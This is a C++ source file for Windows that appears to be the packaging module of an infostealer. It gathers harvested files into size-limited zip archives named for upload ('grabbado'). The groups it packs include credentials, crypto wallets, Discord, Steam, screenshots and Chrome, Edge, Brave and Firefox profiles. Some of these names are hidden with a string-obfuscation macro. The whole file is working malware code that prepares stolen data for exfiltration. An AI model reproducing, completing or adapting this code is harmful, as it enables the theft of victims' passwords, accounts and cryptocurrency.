#include "folder_bundle.h"
#include "crypto.h"
#include "file_utils.h"
#include "zipmem.h"

#include <windows.h>

#include <algorithm>
#include <map>
#include <set>
#include <sstream>
#include <string>
#include <utility>
#include <vector>

namespace {

struct SourceFile {
    std::wstring path;
    std::wstring relative;
    std::wstring group;
    uint64_t size = 0;
};

void enumerate_files(const std::wstring& root, const std::wstring& current,
                     std::vector<SourceFile>& files) {
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(current, L"*").c_str(), &data);
    if (find == INVALID_HANDLE_VALUE) return;
    do {
        if (wcscmp(data.cFileName, L".") == 0 ||
            wcscmp(data.cFileName, L"..") == 0 ||
            (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) {
            continue;
        }
        const std::wstring path = join_path(current, data.cFileName);
        if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            enumerate_files(root, path, files);
            continue;
        }

        std::wstring relative;
        if (path.size() > root.size() &&
            _wcsnicmp(path.c_str(), root.c_str(), root.size()) == 0) {
            relative = path.substr(root.size());
            while (!relative.empty() &&
                   (relative.front() == L'\\' || relative.front() == L'/')) {
                relative.erase(relative.begin());
            }
        } else {
            relative = data.cFileName;
        }
        const size_t separator = relative.find_first_of(L"\\/");
        const std::wstring group =
            separator == std::wstring::npos
                ? L"root"
                : relative.substr(0, separator);
        const uint64_t size =
            (static_cast<uint64_t>(data.nFileSizeHigh) << 32) |
            data.nFileSizeLow;
        files.push_back({path, relative, group, size});
    } while (FindNextFileW(find, &data));
    FindClose(find);
}

bool copy_to_stage(const std::vector<const SourceFile*>& files,
                   const std::wstring& stage) {
    if (!ensure_directory(stage)) return false;
    for (const SourceFile* file : files) {
        const std::wstring destination =
            join_path(stage, file->relative);
        if (!copy_file_if_exists(file->path, destination)) {
            delete_tree(stage);
            return false;
        }
    }
    return true;
}

std::string archive_description(
    const std::wstring& archive_name,
    const std::vector<const SourceFile*>& files) {
    std::map<std::wstring, std::pair<size_t, uint64_t>> groups;
    uint64_t total = 0;
    for (const SourceFile* file : files) {
        auto& group = groups[file->group];
        ++group.first;
        group.second += file->size;
        total += file->size;
    }

    std::ostringstream output;
    output << "ARCHIVE CONTENTS\r\n";
    output << "archive=" << narrow_utf8(archive_name) << "\r\n";
    output << "files=" << files.size() << "\r\n";
    output << "uncompressed_bytes=" << total << "\r\n\r\n";
    output << "groups:\r\n";
    for (const auto& entry : groups) {
        output << "  " << narrow_utf8(entry.first) << " files="
               << entry.second.first << " bytes=" << entry.second.second
               << "\r\n";
    }
    output << "\r\nfiles:\r\n";
    for (const SourceFile* file : files) {
        output << "  " << narrow_utf8(file->relative) << "\t"
               << file->size << "\r\n";
    }
    return output.str();
}

std::wstring safe_group_name(std::wstring value) {
    for (wchar_t& ch : value) {
        if (ch == L'\\' || ch == L'/' || ch == L':' || ch == L'*' ||
            ch == L'?' || ch == L'"' || ch == L'<' || ch == L'>' ||
            ch == L'|') {
            ch = L'_';
        }
    }
    return value.empty() ? L"root" : value;
}

std::wstring display_group(const std::wstring& group) {
    if (_wcsnicmp(group.c_str(), L"FF_", 3) == 0) return L"Firefox";
    if (_wcsicmp(group.c_str(), L"browser") == 0) return L"Browser";
    if (_wcsicmp(group.c_str(), L"apps") == 0) return L"Apps";
    if (_wcsicmp(group.c_str(), L"files") == 0) return L"Recent files";
    if (_wcsicmp(group.c_str(), L"screen") == 0) return L"Screenshots";
    if (_wcsicmp(group.c_str(), L"credentials") == 0) return L"Credentials";
    if (_wcsicmp(group.c_str(), L"system") == 0) return L"System";
    if (_wcsicmp(group.c_str(), L"software") == 0) return L"Software";
    if (_wcsicmp(group.c_str(), L"games") == 0) return L"Games";
    if (_wcsicmp(group.c_str(), XOBFW(L"wallets")) == 0) return XOBFW(L"Wallets");
    if (_wcsicmp(group.c_str(), XOBFW(L"discord")) == 0) return XOBFW(L"Discord");
    if (_wcsicmp(group.c_str(), L"steam") == 0) return L"Steam";
    if (group == L"Chrome" || group == L"Chrome Beta" ||
        group == L"Chrome Dev" || group == L"Chrome Canary") {
        return L"Chrome";
    }
    if (group == L"Edge" || group == L"Edge Beta" ||
        group == L"Edge Dev" || group == L"Edge Canary") {
        return L"Edge";
    }
    if (group == L"Brave" || group == L"Brave Beta" ||
        group == L"Brave Nightly") {
        return L"Brave";
    }
    return safe_group_name(group);
}

std::wstring make_upload_name(
    size_t index,
    const std::set<std::wstring>& groups) {
    std::wstring name =
        L"grabbado " + std::to_wstring(index + 1);
    std::set<std::wstring> displayed;
    for (const std::wstring& group : groups) {
        displayed.insert(display_group(group));
    }
    size_t shown = 0;
    for (const std::wstring& group : displayed) {
        if (shown >= 3) break;
        name += shown == 0 ? L" - " : L" + ";
        name += group;
        ++shown;
    }
    if (displayed.size() > shown) {
        name += L" + " + std::to_wstring(displayed.size() - shown) +
                L" pastas";
    }
    if (displayed.empty()) name += L" - arquivos";
    return name + L".zip";
}

}  // namespace

bool create_folder_bundle(
    const std::wstring& source_dir,
    const std::wstring& bundle_root,
    uint64_t target_bytes,
    uint64_t maximum_bytes,
    std::vector<FolderBundleArchive>& archives) {
    archives.clear();
    if (source_dir.empty() || bundle_root.empty() || target_bytes == 0 ||
        maximum_bytes < target_bytes || !ensure_directory(bundle_root)) {
        return false;
    }

    std::vector<SourceFile> files;
    enumerate_files(source_dir, source_dir, files);
    if (files.empty()) return false;
    std::sort(files.begin(), files.end(),
              [](const SourceFile& left, const SourceFile& right) {
                  return _wcsicmp(left.relative.c_str(),
                                  right.relative.c_str()) < 0;
              });

    std::vector<std::vector<const SourceFile*>> batches;
    std::vector<const SourceFile*> current;
    uint64_t current_bytes = 0;
    for (const SourceFile& file : files) {
        if (!current.empty() &&
            current_bytes + file.size > target_bytes) {
            batches.push_back(current);
            current.clear();
            current_bytes = 0;
        }
        current.push_back(&file);
        current_bytes += file.size;
        if (current_bytes >= target_bytes) {
            batches.push_back(current);
            current.clear();
            current_bytes = 0;
        }
    }
    if (!current.empty()) batches.push_back(current);

    for (size_t index = 0; index < batches.size(); ++index) {
        std::set<std::wstring> groups;
        for (const SourceFile* file : batches[index]) {
            groups.insert(file->group);
        }
        const std::wstring upload_name =
            make_upload_name(index, groups);
        const std::wstring zip_path =
            join_path(bundle_root, upload_name);
        const std::wstring stage = join_path(
            bundle_root, L"stage_" + std::to_wstring(index + 1));
        if (!copy_to_stage(batches[index], stage)) return false;

        if (!write_utf8_file(
                join_path(stage, L"ARCHIVE_CONTENTS.txt"),
                archive_description(upload_name, batches[index]))) {
            delete_tree(stage);
            return false;
        }
        const bool created = create_zip(stage, zip_path);
        delete_tree(stage);
        if (!created) return false;

        const uint64_t bytes = file_size_bytes(zip_path);
        if (bytes == 0 || bytes > maximum_bytes) {
            DeleteFileW(zip_path.c_str());
            return false;
        }

        FolderBundleArchive archive;
        archive.path = zip_path;
        archive.upload_name = upload_name;
        archive.groups.assign(groups.begin(), groups.end());
        archive.files = batches[index].size();
        archive.bytes = bytes;
        archive.sha256 = sha256_file(zip_path);
        if (archive.sha256.empty()) return false;
        archives.push_back(std::move(archive));
    }
    return !archives.empty();
}
